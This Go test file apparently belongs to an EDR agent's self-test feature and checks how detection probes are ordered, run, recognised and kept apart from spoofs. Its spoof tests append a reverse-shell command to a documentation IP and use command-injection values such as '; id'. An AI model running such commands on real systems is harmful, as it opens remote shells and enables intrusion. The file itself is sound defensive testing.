// SPDX-License-Identifier: LicenseRef-Zyvor-Production-2.0
package edr

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"
)

const (
	selfTestAdmin    = "selftest-admin-token-0123456789"
	selfTestAgentExe = "/usr/local/bin/kavach"
	selfTestAgentPID = 4242
)

type selfTestEnvT struct {
	t     *testing.T
	store *Store
	srv   *httptest.Server
	clock time.Time
}

func newSelfTestServer(t *testing.T, on bool) *selfTestEnvT {
	t.Helper()
	if on {
		t.Setenv(selfTestEnv, "1")
	} else {
		t.Setenv(selfTestEnv, "")
	}
	store, err := NewStore(filepath.Join(t.TempDir(), "findings.jsonl"), 100)
	if err != nil {
		t.Fatal(err)
	}
	registry, err := OpenCredentialRegistry(filepath.Join(t.TempDir(), "agents.json"))
	if err != nil {
		t.Fatal(err)
	}
	e := &selfTestEnvT{t: t, store: store, clock: time.Now()}
	e.srv = httptest.NewServer(APIWithCredentials(selfTestAdmin, store, registry))
	t.Cleanup(e.srv.Close)
	if on {
		store.selfTest.now = func() time.Time { return e.clock }
	}
	return e
}

func (e *selfTestEnvT) call(method, path, token string, in, out any) int {
	e.t.Helper()
	var body io.Reader
	if in != nil {
		b, err := json.Marshal(in)
		if err != nil {
			e.t.Fatal(err)
		}
		body = bytes.NewReader(b)
	}
	req, err := http.NewRequest(method, e.srv.URL+path, body)
	if err != nil {
		e.t.Fatal(err)
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		e.t.Fatal(err)
	}
	defer resp.Body.Close()
	if out != nil && resp.StatusCode == http.StatusOK {
		if err := json.NewDecoder(resp.Body).Decode(out); err != nil {
			e.t.Fatal(err)
		}
	}
	return resp.StatusCode
}

func (e *selfTestEnvT) order(host string) SelfTestResult {
	e.t.Helper()
	var r SelfTestResult
	if code := e.call("POST", "/v1/selftest/orders", selfTestAdmin, map[string]string{"host": host}, &r); code != 200 {
		e.t.Fatalf("order: %d", code)
	}
	return r
}

func (e *selfTestEnvT) result(id string) SelfTestResult {
	e.t.Helper()
	var out struct{ Results []SelfTestResult }
	if code := e.call("GET", "/v1/selftest?id="+id, selfTestAdmin, nil, &out); code != 200 || len(out.Results) != 1 {
		e.t.Fatalf("result: %d %+v", code, out)
	}
	return out.Results[0]
}

func (e *selfTestEnvT) send(events ...Event) {
	e.t.Helper()
	if code := e.call("POST", "/v1/events/batch", selfTestAdmin, events, nil); code != 200 {
		e.t.Fatalf("events: %d", code)
	}
}

// agent runs the real agent-side runner against the server. Instead of starting a process it hands the code to probed.
func (e *selfTestEnvT) agent(host string, probed func(selfTestProbe, string)) error {
	runner := &selfTestRunner{endpoint: e.srv.URL, token: selfTestAdmin, host: host, client: http.DefaultClient,
		run: func(_ context.Context, p selfTestProbe, code string, started func()) error {
			started()
			probed(p, code)
			return nil
		}}
	return runner.once(context.Background())
}

// probeEvent is what a sensor reports for a probe the agent in this test process started.
func probeEvent(t *testing.T, host string, pid int, code string) Event {
	t.Helper()
	exe, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	return Event{Time: time.Now().UTC(), Host: host, PID: pid, PPID: os.Getpid(), UID: 0, Executable: "/usr/bin/bash", ParentExe: exe,
		ProcessStart: "100", Command: selfTestProbes[0].command("/bin/bash", code)}
}

func rules(f []Finding) []string {
	out := []string{}
	for _, x := range f {
		out = append(out, x.Rule)
	}
	slices.Sort(out)
	return out
}

func TestSelfTestProbeCommand(t *testing.T) {
	code := strings.Repeat("0123456789abcdef", 2)
	for _, p := range selfTestProbes {
		for _, program := range p.Programs {
			cmd := p.command(program, code)
			if MaskSecrets(cmd) != cmd {
				t.Fatalf("masking changes the probe command: %q", MaskSecrets(cmd))
			}
			if got, c, ok := parseSelfTestCommand(cmd); !ok || got.ID != p.ID || c != code {
				t.Fatalf("not recognised: %q", cmd)
			}
			found := Detect(Event{Host: "h", PID: 1, Executable: program, Command: cmd, Time: time.Now()})
			if !slices.Contains(rules(found), p.Rule) {
				t.Fatalf("%s does not raise %s: %v", p.ID, p.Rule, rules(found))
			}
			for _, changed := range []string{cmd + " ; id", "sudo " + cmd, strings.Replace(cmd, "192.0.2.1", "203.0.113.9", 1),
				strings.Replace(cmd, `: "$1"`, `eval "$1"`, 1), "grep " + selfTestMarker + code} {
				if _, _, ok := parseSelfTestCommand(changed); ok {
					t.Fatalf("taken for a probe: %q", changed)
				}
			}
		}
	}
}

func TestSelfTestProven(t *testing.T) {
	e := newSelfTestServer(t, true)
	order := e.order("web-1")
	if order.State != selfTestPending || order.Stage != "ordered" {
		t.Fatalf("%+v", order)
	}
	if code := e.call("POST", "/v1/selftest/orders", selfTestAdmin, map[string]string{"host": "web-1"}, nil); code != http.StatusConflict {
		t.Fatalf("a second order while one waits: %d", code)
	}
	var ev Event
	if err := e.agent("web-1", func(_ selfTestProbe, code string) { ev = probeEvent(t, "web-1", 900, code) }); err != nil {
		t.Fatal(err)
	}
	if r := e.result(order.ID); r.State != selfTestPending || r.Stage != "run" {
		t.Fatalf("%+v", r)
	}
	e.clock = e.clock.Add(2 * time.Second)
	e.send(ev)
	r := e.result(order.ID)
	if r.State != selfTestProven || r.Stage != "detected" || r.DelayMS != 2000 {
		t.Fatalf("%+v", r)
	}
	if len(r.Findings) == 0 {
		t.Fatal("the probe's findings are not shown")
	}
	for _, f := range r.Findings {
		if !slices.Contains(f.Tags, selfTestTag) || !strings.HasPrefix(f.Description, "[Kavach self-test probe] ") {
			t.Fatalf("not labelled: %+v", f)
		}
	}
	if got := append(e.store.List(), e.store.Recent()...); len(got) != 0 {
		t.Fatalf("probe findings reached the findings list: %v", rules(got))
	}
	var incidents []any
	if code := e.call("GET", "/v1/incidents", selfTestAdmin, nil, &incidents); code != 200 || len(incidents) != 0 {
		t.Fatalf("incidents: %d %v", code, incidents)
	}
	e.clock = e.clock.Add(selfTestStaleAfter + time.Minute)
	if r := e.result(order.ID); r.State != selfTestStale {
		t.Fatalf("%+v", r)
	}
}

func TestSelfTestSpoofsStayReal(t *testing.T) {
	for name, change := range map[string]func(*Event){
		"another parent":         func(ev *Event) { ev.PPID++ },
		"another parent program": func(ev *Event) { ev.ParentExe = "/usr/bin/bash" },
		"another host":           func(ev *Event) { ev.Host = "web-2" },
		"added command":          func(ev *Event) { ev.Command += " ; bash -i >& /dev/tcp/203.0.113.9/4444" },
	} {
		t.Run(name, func(t *testing.T) {
			e := newSelfTestServer(t, true)
			order := e.order("web-1")
			var ev Event
			if err := e.agent("web-1", func(_ selfTestProbe, code string) { ev = probeEvent(t, "web-1", 900, code) }); err != nil {
				t.Fatal(err)
			}
			change(&ev)
			e.send(ev)
			if got := rules(e.store.List()); !slices.Contains(got, "shell-network-redirection") {
				t.Fatalf("not stored as real: %v", got)
			}
			if r := e.result(order.ID); r.State == selfTestProven || len(r.Findings) != 0 {
				t.Fatalf("%+v", r)
			}
		})
	}
	t.Run("late", func(t *testing.T) {
		e := newSelfTestServer(t, true)
		order := e.order("web-1")
		var ev Event
		if err := e.agent("web-1", func(_ selfTestProbe, code string) { ev = probeEvent(t, "web-1", 900, code) }); err != nil {
			t.Fatal(err)
		}
		e.clock = e.clock.Add(selfTestWindow + time.Second)
		e.send(ev)
		if r := e.result(order.ID); r.State != selfTestFailed {
			t.Fatalf("%+v", r)
		}
		if len(e.store.List()) == 0 {
			t.Fatal("a late event must be stored as real")
		}
	})
}

func TestSelfTestReusedAndUnknownCodeAlert(t *testing.T) {
	e := newSelfTestServer(t, true)
	order := e.order("web-1")
	var code string
	if err := e.agent("web-1", func(_ selfTestProbe, c string) { code = c }); err != nil {
		t.Fatal(err)
	}
	e.send(probeEvent(t, "web-1", 900, code))
	e.send(probeEvent(t, "web-1", 901, code))
	got := rules(e.store.List())
	if !slices.Contains(got, "selftest-code-reused") || !slices.Contains(got, "shell-network-redirection") {
		t.Fatalf("reused code: %v", got)
	}
	if r := e.result(order.ID); r.State != selfTestProven {
		t.Fatalf("%+v", r)
	}
	e.send(probeEvent(t, "web-1", 902, strings.Repeat("ab", 16)))
	if got := rules(e.store.List()); !slices.Contains(got, "selftest-unknown-code") {
		t.Fatalf("unknown code: %v", got)
	}
}

func TestSelfTestRed(t *testing.T) {
	e := newSelfTestServer(t, true)

	// The agent is stopped, or cannot reach or trust the server.
	order := e.order("web-1")
	e.clock = e.clock.Add(selfTestClaimWithin + time.Second)
	if r := e.result(order.ID); r.State != selfTestCouldNotRun || r.Stage != "ordered" {
		t.Fatalf("%+v", r)
	}
	ran := false
	if err := e.agent("web-1", func(selfTestProbe, string) { ran = true }); err != nil || ran {
		t.Fatalf("an expired order was run (%v)", err)
	}

	// The probe runs and nothing is delivered.
	order = e.order("web-1")
	if err := e.agent("web-1", func(selfTestProbe, string) {}); err != nil {
		t.Fatal(err)
	}
	e.clock = e.clock.Add(selfTestWindow + time.Second)
	if r := e.result(order.ID); r.State != selfTestFailed || r.Stage != "run" {
		t.Fatalf("%+v", r)
	}

	// The agent cannot run the probe.
	order = e.order("web-1")
	runner := &selfTestRunner{endpoint: e.srv.URL, token: selfTestAdmin, host: "web-1", client: http.DefaultClient,
		run: func(context.Context, selfTestProbe, string, func()) error { return os.ErrNotExist }}
	if err := runner.once(context.Background()); err != nil {
		t.Fatal(err)
	}
	if r := e.result(order.ID); r.State != selfTestCouldNotRun || r.Reason == "" {
		t.Fatalf("%+v", r)
	}

	var all struct{ Results []SelfTestResult }
	if code := e.call("GET", "/v1/selftest?host=web-9", selfTestAdmin, nil, &all); code != 200 || len(all.Results) != 1 || all.Results[0].State != selfTestUntested {
		t.Fatalf("%d %+v", code, all)
	}
}

func TestSelfTestAuthAndOff(t *testing.T) {
	e := newSelfTestServer(t, true)
	in := map[string]string{"host": "web-1"}
	if code := e.call("POST", "/v1/selftest/orders", "", in, nil); code != http.StatusUnauthorized {
		t.Fatalf("anonymous order: %d", code)
	}
	if code := e.call("GET", "/v1/selftest/agent?host=web-1", "not-a-credential-0123456789abcdef", nil, nil); code != http.StatusUnauthorized {
		t.Fatalf("anonymous agent: %d", code)
	}
	var issued map[string]string
	if code := e.call("POST", "/v1/agents/enroll", selfTestAdmin, map[string]string{"host": "web-2"}, &issued); code != 200 {
		t.Fatalf("enroll: %d", code)
	}
	if code := e.call("POST", "/v1/selftest/orders", issued["token"], in, nil); code != http.StatusUnauthorized {
		t.Fatalf("a host credential ordered a probe: %d", code)
	}
	if code := e.call("GET", "/v1/selftest/agent?host=web-1", issued["token"], nil, nil); code != http.StatusUnauthorized {
		t.Fatalf("one host read another's order: %d", code)
	}
	if code := e.call("GET", "/v1/selftest/agent?host=web-2", issued["token"], nil, nil); code != http.StatusNoContent {
		t.Fatalf("a host with nothing ordered: %d", code)
	}

	off := newSelfTestServer(t, false)
	if code := off.call("POST", "/v1/selftest/orders", selfTestAdmin, in, nil); code != http.StatusConflict {
		t.Fatalf("off: %d", code)
	}
	off.send(probeEvent(t, "web-1", 900, strings.Repeat("ab", 16)))
	if got := rules(off.store.List()); !slices.Contains(got, "shell-network-redirection") || slices.Contains(got, "selftest-unknown-code") {
		t.Fatalf("off: %v", got)
	}
	if NewScanner("/proc", "h").selfTestEnabled() {
		t.Fatal("an agent allows probes without being asked to")
	}
}

func TestSelfTestAgentRunsOnlyItsOwnProbes(t *testing.T) {
	for name, work := range map[string]selfTestWork{
		"unknown probe": {ID: "1", Probe: "rm-rf", Code: strings.Repeat("ab", 16)},
		"code not hex":  {ID: "1", Probe: "shell-network-redirection", Code: "x; id"},
	} {
		t.Run(name, func(t *testing.T) {
			var refused string
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.Method == http.MethodGet {
					_ = json.NewEncoder(w).Encode(work)
					return
				}
				var in selfTestReport
				_ = json.NewDecoder(r.Body).Decode(&in)
				refused += in.Refused
				w.WriteHeader(http.StatusNoContent)
			}))
			defer srv.Close()
			runner := &selfTestRunner{endpoint: srv.URL, host: "h", client: http.DefaultClient,
				run: func(context.Context, selfTestProbe, string, func()) error { t.Fatal("ran"); return nil }}
			if err := runner.once(context.Background()); err != nil {
				t.Fatal(err)
			}
			if refused == "" {
				t.Fatal("not refused")
			}
		})
	}
}

// The real probe, seen by the real polling sensor, is recognised by the server's own matching.
func TestSelfTestRealProbeIsSeen(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("needs /proc")
	}
	probe, code := selfTestProbes[0], strings.Repeat("cd", 16)
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	started, done := make(chan struct{}), make(chan error, 1)
	begin := time.Now()
	go func() { done <- runSelfTestProbe(ctx, probe, code, func() { close(started) }) }()
	select {
	case <-started:
	case err := <-done:
		t.Skipf("probe not run here: %v", err)
	}
	scanner := NewScanner("/proc", "h")
	var seen Event
	for i := 0; i < 100 && seen.PID == 0; i++ {
		for _, ev := range scanner.Scan(time.Now()) {
			if ev.PPID == os.Getpid() && strings.Contains(ev.Command, code) {
				seen = ev
			}
		}
		time.Sleep(20 * time.Millisecond)
	}
	if seen.PID == 0 {
		t.Fatal("the sensor did not see the probe")
	}
	if _, c, ok := parseSelfTestCommand(seen.Command); !ok || c != code {
		t.Fatalf("reported command is not recognised: %q", seen.Command)
	}
	if exe, _ := os.Executable(); seen.ParentExe != exe {
		t.Fatalf("parent %q, want %q", seen.ParentExe, exe)
	}
	if !slices.Contains(rules(Detect(seen)), probe.Rule) {
		t.Fatalf("rule not raised for %q run as %q", seen.Command, seen.Executable)
	}
	cancel() // closes the probe's input, which ends it
	select {
	case err := <-done:
		if err != nil {
			t.Fatal(err)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("the probe did not end")
	}
	if time.Since(begin) >= selfTestHold {
		t.Fatal("the probe ran out its time instead of ending")
	}
}

// The kernel exec sensor leaves out what the agent itself starts, except a probe.
func TestSelfTestProbeIsNotHiddenFromKernelExec(t *testing.T) {
	s := NewScanner(t.TempDir(), "h")
	exec := func(pid int, args string) {
		s.noteKernelExec(KernelEvent{PID: uint32(pid), PPID: uint32(os.Getpid()), Path: "/bin/bash", Comm: "bash", Args: args}, time.Now())
	}
	exec(900, "/bin/bash -c true")
	exec(901, selfTestProbes[0].command("/bin/bash", strings.Repeat("ab", 16)))
	if got := s.DrainKernelExecs(); len(got) != 1 || got[0].PID != 901 {
		t.Fatalf("%+v", got)
	}
}
